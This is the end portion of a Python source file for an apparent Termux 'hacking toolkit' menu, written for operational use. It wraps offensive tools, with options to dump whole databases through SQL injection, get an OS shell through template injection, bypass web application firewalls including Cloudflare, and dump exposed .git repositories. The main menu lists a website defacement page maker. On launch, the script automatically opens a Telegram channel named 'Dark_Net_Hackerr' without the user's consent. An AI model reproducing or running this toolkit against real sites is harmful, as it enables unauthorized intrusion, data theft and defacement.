    print(f"  {G}[3]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"waybackpack {ask('Domain: ')} -d {ask('Out dir: ')}")
    elif ch == "2": _run(f"waybackpack {ask('Domain: ')} --list")
    elif ch == "3": _run(ask("Command: "))

def tool_katana():
    _header("KATANA • NEXT-GEN CRAWLER")
    if not _has_cmd("katana"):
        if not _install_go_tool("katana",
                "github.com/projectdiscovery/katana/cmd/katana@latest"):
            return
    print(f"{BG}Examples:{D}")
    print(f"  {C}katana -u http://t.com{D}             {Y}basic{D}")
    print(f"  {C}katana -u URL -d 3{D}                 {Y}depth 3{D}")
    print(f"  {C}katana -list urls.txt{D}              {Y}bulk{D}\n")
    print(f"  {G}[1]{D} Basic crawl")
    print(f"  {G}[2]{D} Depth 3")
    print(f"  {G}[3]{D} Bulk list")
    print(f"  {G}[4]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"katana -u {ask('URL: ')}")
    elif ch == "2": _run(f"katana -u {ask('URL: ')} -d 3")
    elif ch == "3": _run(f"katana -list {ask('URLs file: ')}")
    elif ch == "4": _run(ask("Command: "))

def tool_naabu():
    _header("NAABU • FAST PORT SCANNER")
    if not _has_cmd("naabu"):
        if not _install_go_tool("naabu",
                "github.com/projectdiscovery/naabu/v2/cmd/naabu@latest"):
            return
    print(f"{BG}Examples:{D}")
    print(f"  {C}naabu -host t.com{D}                  {Y}basic{D}")
    print(f"  {C}naabu -host t.com -p -{D}             {Y}all ports{D}\n")
    print(f"  {G}[1]{D} Basic port scan")
    print(f"  {G}[2]{D} All ports")
    print(f"  {G}[3]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"naabu -host {ask('Host: ')}")
    elif ch == "2": _run(f"naabu -host {ask('Host: ')} -p -")
    elif ch == "3": _run(ask("Command: "))

def tool_tplmap():
    _header("TPLMAP • TEMPLATE INJECTION SCANNER")
    if not _ensure_install("Tplmap", "tplmap",
                           "git clone https://github.com/epinna/tplmap.git $HOME/tplmap"): return
    print(f"{BG}Examples:{D}")
    print(f"  {C}tplmap -u \"http://t.com/?name=x\"{D}   {Y}scan URL{D}\n")
    print(f"  {G}[1]{D} Scan URL")
    print(f"  {G}[2]{D} OS shell via SSTI")
    print(f"  {G}[3]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"python3 $HOME/tplmap/tplmap.py -u '{ask('URL: ')}'")
    elif ch == "2": _run(f"python3 $HOME/tplmap/tplmap.py -u '{ask('URL: ')}' --os-shell")
    elif ch == "3": _run(ask("Command: "))

def tool_ghauri():
    _header("GHAURI • SQLI SCANNER (SQLMAP ALTERNATIVE)")
    if not _ensure_install("Ghauri", "ghauri", "pip install ghauri"): return
    print(f"{BG}Examples:{D}")
    print(f"  {C}ghauri -u \"http://t.com/?id=1\"{D}      {Y}basic{D}")
    print(f"  {C}ghauri -u URL --dbs{D}                {Y}list DBs{D}\n")
    print(f"  {G}[1]{D} Basic scan")
    print(f"  {G}[2]{D} List databases")
    print(f"  {G}[3]{D} Dump all")
    print(f"  {G}[4]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f'ghauri -u "{ask("URL: ")}" --batch')
    elif ch == "2": _run(f'ghauri -u "{ask("URL: ")}" --dbs --batch')
    elif ch == "3": _run(f'ghauri -u "{ask("URL: ")}" --dump-all --batch')
    elif ch == "4": _run(ask("Command: "))

def tool_cmseek():
    _header("CMSEEK • CMS DETECTION & EXPLOIT")
    if not _has_cmd("cmseek"):
        if not _ensure_install("CMSeeK", "cmseek",
                "git clone https://github.com/Tuhinshubhra/CMSeeK.git $HOME/CMSeeK && "
                "cd $HOME/CMSeeK && pip install -r requirements.txt"): return
        return
    print(f"{BG}Examples:{D}")
    print(f"  {C}cmseek -u http://t.com{D}             {Y}detect CMS{D}\n")
    print(f"  {G}[1]{D} Detect CMS")
    print(f"  {G}[2]{D} Deep scan")
    print(f"  {G}[3]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"python3 $HOME/CMSeeK/cmseek.py -u {ask('URL: ')}")
    elif ch == "2": _run(f"python3 $HOME/CMSeeK/cmseek.py -u {ask('URL: ')} --batch")
    elif ch == "3": _run(ask("Command: "))

def tool_sqlmap_bypass():
    _header("SQLMAP WAF BYPASS HELPER")
    if not _ensure_install("SQLMap", "sqlmap", "pip install sqlmap"): return
    print(f"{Y}[i]{D} Common tamper chain: space2comment,between,randomcase\n")
    print(f"  {G}[1]{D} Standard tamper bypass")
    print(f"  {G}[2]{D} Cloudflare bypass")
    print(f"  {G}[3]{D} Custom tamper")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    u = None
    if ch == "1":
        u = ask("URL: ")
        _run(f'sqlmap -u "{u}" --tamper=space2comment,between,randomcase --batch --random-agent')
    elif ch == "2":
        u = ask("URL: ")
        _run(f'sqlmap -u "{u}" --tamper=space2comment,charencode --batch --random-agent --delay=1')
    elif ch == "3":
        u = ask("URL: "); t = ask("Tamper chain: ")
        _run(f'sqlmap -u "{u}" --tamper={t} --batch')

# ---- NEW v3.7 Web Hacking Tools (Termux non-root) ----

def tool_feroxbuster():
    _header("FEROXBUSTER • FAST CONTENT DISCOVERY")
    print(f"{Y}[!]{D} Feroxbuster is Rust-based, not on Termux default repo.")
    print(f"{Y}[i]{D} Alternative: use built-in ffuf/gobuster/dirsearch.")
    print(f"{Y}[i]{D} Or install via: cargo install feroxbuster (needs Rust)")
    print(f"\n  {G}[1]{D} Try ffuf instead (recommended)")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "1":
        tool_ffuf()

def tool_x8():
    _header("X8 • PARAMETER DISCOVERY (RUST)")
    print(f"{Y}[!]{D} X8 is Rust-based. Use built-in Parameter Finder (option 5) instead.")
    print(f"{Y}[i]{D} Or: cargo install x8")
    print(f"\n  {G}[1]{D} Open built-in Parameter Finder")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "1":
        tool_parameter_finder()

def tool_sslscan():
    _header("SSLSCAN • SSL/TLS CONFIG SCANNER")
    if not _ensure_install("SSLScan", "sslscan", "pkg install -y sslscan"): return
    print(f"{BG}Examples:{D}")
    print(f"  {C}sslscan site.com{D}                  {Y}basic{D}")
    print(f"  {C}sslscan --no-failed site.com{D}       {Y}only passed{D}\n")
    print(f"  {G}[1]{D} Basic scan")
    print(f"  {G}[2]{D} Only passed ciphers")
    print(f"  {G}[3]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"sslscan {ask('Host: ')}")
    elif ch == "2": _run(f"sslscan --no-failed {ask('Host: ')}")
    elif ch == "3": _run(ask("Command: "))

def tool_wpprobe():
    _header("WPPROBE • WORDPRESS DETECTION")
    if not _ensure_install("WPProbe", "wpprobe", "pip install wpprobe"): 
        print(f"{Y}[i]{D} Fallback: use WPScan (tool 3) or CMSeeK (tool 38).")
        return
    print(f"{G}[1]{D} Detect WP")
    print(f"{G}[2]{D} Custom")
    print(f"{R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"wpprobe -u {ask('URL: ')}")
    elif ch == "2": _run(ask("Command: "))

def tool_wapiti():
    _header("WAPITI • WEB VULN SCANNER")
    if not _ensure_install("Wapiti", "wapiti", "pip install wapiti3"): return
    print(f"{BG}Examples:{D}")
    print(f"  {C}wapiti -u http://t.com{D}                {Y}basic{D}")
    print(f"  {C}wapiti -u URL -m xss,sqli{D}            {Y}modules{D}\n")
    print(f"  {G}[1]{D} Basic scan")
    print(f"  {G}[2]{D} XSS + SQLi only")
    print(f"  {G}[3]{D} Full scan")
    print(f"  {G}[4]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"wapiti -u {ask('URL: ')}")
    elif ch == "2": _run(f"wapiti -u {ask('URL: ')} -m xss,sqli")
    elif ch == "3": _run(f"wapiti -u {ask('URL: ')} -m all")
    elif ch == "4": _run(ask("Command: "))

def tool_gitleaks():
    _header("GITLEAKS • SECRETS SCANNER")
    if not _has_cmd("gitleaks"):
        if not _install_go_tool("gitleaks",
                "github.com/gitleaks/gitleaks/v8@latest"):
            return
    print(f"{BG}Examples:{D}")
    print(f"  {C}gitleaks detect --source=. -v{D}       {Y}scan local repo{D}")
    print(f"  {C}gitleaks detect --source=https://...{D} {Y}scan remote{D}\n")
    print(f"  {G}[1]{D} Scan current dir")
    print(f"  {G}[2]{D} Scan a path")
    print(f"  {G}[3]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run("gitleaks detect --source=. -v")
    elif ch == "2": _run(f"gitleaks detect --source={ask('Path: ')} -v")
    elif ch == "3": _run(ask("Command: "))

def tool_secretfinder():
    _header("SECRETFINDER • JS SECRET SCANNER")
    if not _has_cmd("secretfinder"):
        print(f"{Y}[!]{D} SecretFinder not installed.")
        if ask("Install now? (y/n): ").lower() != "y":
            return
        _run("pkg install -y git python && "
             "git clone https://github.com/m4ll0k/SecretFinder.git $HOME/SecretFinder && "
             "cd $HOME/SecretFinder && pip install -r requirements.txt")
        return
    print(f"{G}[1]{D} Scan JS URL")
    print(f"{G}[2]{D} Scan with output")
    print(f"{G}[3]{D} Custom")
    print(f"{R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"python3 $HOME/SecretFinder/SecretFinder.py -i {ask('JS URL: ')} -e")
    elif ch == "2": _run(f"python3 $HOME/SecretFinder/SecretFinder.py -i {ask('JS URL: ')} -o {ask('Output: ')} -e")
    elif ch == "3": _run(ask("Command: "))

def tool_linkfinder():
    _header("LINKFINDER • JS ENDPOINT EXTRACTOR")
    if not _has_cmd("linkfinder"):
        print(f"{Y}[!]{D} LinkFinder not installed.")
        if ask("Install now? (y/n): ").lower() != "y":
            return
        _run("pkg install -y git python && "
             "git clone https://github.com/GerbenJavado/LinkFinder.git $HOME/LinkFinder && "
             "cd $HOME/LinkFinder && pip install -r requirements.txt")
        return
    print(f"{G}[1]{D} Extract endpoints")
    print(f"{G}[2]{D} With HTML output")
    print(f"{G}[3]{D} Custom")
    print(f"{R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"python3 $HOME/LinkFinder/linkfinder.py -i {ask('JS URL: ')} -o cli")
    elif ch == "2": _run(f"python3 $HOME/LinkFinder/linkfinder.py -i {ask('JS URL: ')} -o {ask('HTML out: ')}")
    elif ch == "3": _run(ask("Command: "))

def tool_gitdumper():
    _header("GITDUMPER • .GIT EXPOSURE DUMPER")
    if not _has_cmd("git-dumper"):
        if not _ensure_install("GitDumper", "git-dumper",
                "pip install git-dumper"):
            return
    print(f"{G}[1]{D} Dump exposed .git")
    print(f"{G}[2]{D} Custom")
    print(f"{R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1":
        _run(f"git-dumper {ask('Target URL (with /.git/): ')} {ask('Output dir: ')}")
    elif ch == "2": _run(ask("Command: "))

def tool_s3scanner():
    _header("S3SCANNER • AWS S3 BUCKET SCANNER")
    if not _ensure_install("S3Scanner", "s3scanner", "pip install s3scanner"): return
    print(f"{G}[1]{D} Scan single bucket")
    print(f"{G}[2]{D} Scan from file")
    print(f"{G}[3]{D} Custom")
    print(f"{R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"s3scanner scan -b {ask('Bucket name: ')}")
    elif ch == "2": _run(f"s3scanner scan -f {ask('Buckets file: ')}")
    elif ch == "3": _run(ask("Command: "))

# ============================================================
#   TOOLKIT MENU
# ============================================================
TOOL_MENU = [
    ("1",  "SQLMap",             tool_sqlmap),
    ("2",  "Nmap",               tool_nmap),
    ("3",  "WPScan",             tool_wpscan),
    ("4",  "Hydra",              tool_hydra),
    ("5",  "Metasploit",         tool_metasploit),
    ("6",  "Dirsearch",          tool_dirsearch),
    ("7",  "Subfinder",          tool_subfinder),
    ("8",  "Gobuster",           tool_gobuster),
    ("9",  "Nikto",              tool_nikto),
    ("10", "WhatWeb",            tool_whatweb),
    ("11", "Nuclei",             tool_nuclei),
    ("12", "ffuf",               tool_ffuf),
    ("13", "Wfuzz",              tool_wfuzz),
    ("14", "XSStrike",           tool_xsstrike),
    ("15", "Commix",             tool_commix),
    ("16", "theHarvester",       tool_theharvester),
    ("17", "WAFW00F",            tool_wafw00f),
    ("18", "httpx",              tool_httpx),
    ("19", "Proot Linux",        tool_proot),
    ("20", "Waybackurls",        tool_waybackurls),
    ("21", "Gau",                tool_gau),
    ("22", "Dalfox",             tool_dalfox),
    ("23", "Arjun",              tool_arjun),
    ("24", "ParamSpider",        tool_paramspider),
    ("25", "Assetfinder",        tool_assetfinder),
    ("26", "Amass",              tool_amass),
    ("27", "Corsy",              tool_corsy),
    ("28", "Masscan",            tool_masscan),
    ("29", "Jaeles",             tool_jaeles),
    ("30", "Hakrawler",          tool_hakrawler),
    ("31", "Gospider",           tool_gospider),
    ("32", "DIRB",               tool_dirb),
    ("33", "Waybackpack",        tool_waybackpack),
    ("34", "Katana",             tool_katana),
    ("35", "Naabu",              tool_naabu),
    ("36", "Tplmap",             tool_tplmap),
    ("37", "Ghauri",             tool_ghauri),
    ("38", "CMSeeK",             tool_cmseek),
    ("39", "SQLMap WAF Bypass",  tool_sqlmap_bypass),
    ("40", "Feroxbuster",        tool_feroxbuster),
    ("41", "X8",                 tool_x8),
    ("42", "SSLScan",            tool_sslscan),
    ("43", "WPProbe",            tool_wpprobe),
    ("44", "Wapiti",             tool_wapiti),
    ("45", "Gitleaks",           tool_gitleaks),
    ("46", "SecretFinder",       tool_secretfinder),
    ("47", "LinkFinder",         tool_linkfinder),
    ("48", "GitDumper",          tool_gitdumper),
    ("49", "S3Scanner",          tool_s3scanner),
]

def tool_toolkit():
    while True:
        banner()
        w = term_width()
        print(f"{BG}{B}╔══ HACKING TOOLKIT MANAGER ══╗{D}".center(w))
        print(f"{Y}[i]{D} All tools with auto-install + examples.\n")
        for key, name, _ in TOOL_MENU:
            print(f"  {G}[{key:>2}]{D}  {name}")
        print(f"\n  {R}[0]{D}  Back to main menu\n")
        ch = ask("Select tool: ")

        if ch == "0" or not ch:
            return
        for key, name, fn in TOOL_MENU:
            if ch == key:
                fn()
                return
        print(f"{R}Invalid choice.{D}"); time.sleep(0.6)

# ============================================================
#   MAIN MENU
# ============================================================
def menu():
    while True:
        banner()
        w = term_width()
        print(f"{BG}{B}  M A I N   M E N U  {D}")
        print(f"{BG}{'─' * w}{D}")
        print(f"{G}[1]{D} Admin Panel Finder  {BG}(200 OK only • fast){D}")
        print(f"{G}[2]{D} Vulnerability Scanner {BG}(URL Only){D}")
        print(f"{G}[3]{D} Deface Page Maker")
        print(f"{G}[4]{D} Hacking Toolkit      {BG}(49 tools){D}")
        print(f"{G}[5]{D} Parameter Finder     {BG}(GET/POST/JSON){D}")
        print(f"{R}[0]{D} Exit")
        print(f"{BG}{'─' * w}{D}\n")
        ch = ask("Select option: ")

        if ch == "0":
            print(f"\n{BG}Thanks For Using This. Goodbye.{D}\n"); sys.exit(0)
        elif ch == "1":
            try: tool_admin_finder()
            except KeyboardInterrupt: pass
        elif ch == "2":
            try: tool_vuln_scanner()
            except KeyboardInterrupt: pass
        elif ch == "3":
            try: tool_deface_maker()
            except KeyboardInterrupt: pass
        elif ch == "4":
            try: tool_toolkit()
            except KeyboardInterrupt: pass
        elif ch == "5":
            try: tool_parameter_finder()
            except KeyboardInterrupt: pass
        elif ch == "":
            continue
        else:
            print(f"{R}Invalid choice.{D}"); time.sleep(0.6)
# ============================================================
#   AUTO-OPEN TELEGRAM ON STARTUP (Termux-safe)
# ============================================================
def _auto_open_telegram():
    url = "https://t.me/Dark_Net_Hackerr"
    if shutil.which("termux-open-url"):
        os.system(f"termux-open-url {url}")
        return
    if shutil.which("am"):
        os.system(f'am start -a android.intent.action.VIEW -d "{url}" >/dev/null 2>&1')
        return
    if shutil.which("xdg-open"):
        os.system(f'xdg-open "{url}" >/dev/null 2>&1')
        return
    try:
        import webbrowser
        webbrowser.open(url)
    except Exception:
        pass


if __name__ == "__main__":
    try:
        _auto_open_telegram()
        splash()
        menu()
    except KeyboardInterrupt:
        print(f"\n{Y}Interrupted.{D}\n"); sys.exit(0)
    except Exception as e:
        print(f"\n{R}[!] Fatal error:{D} {e}")
        sys.exit(1)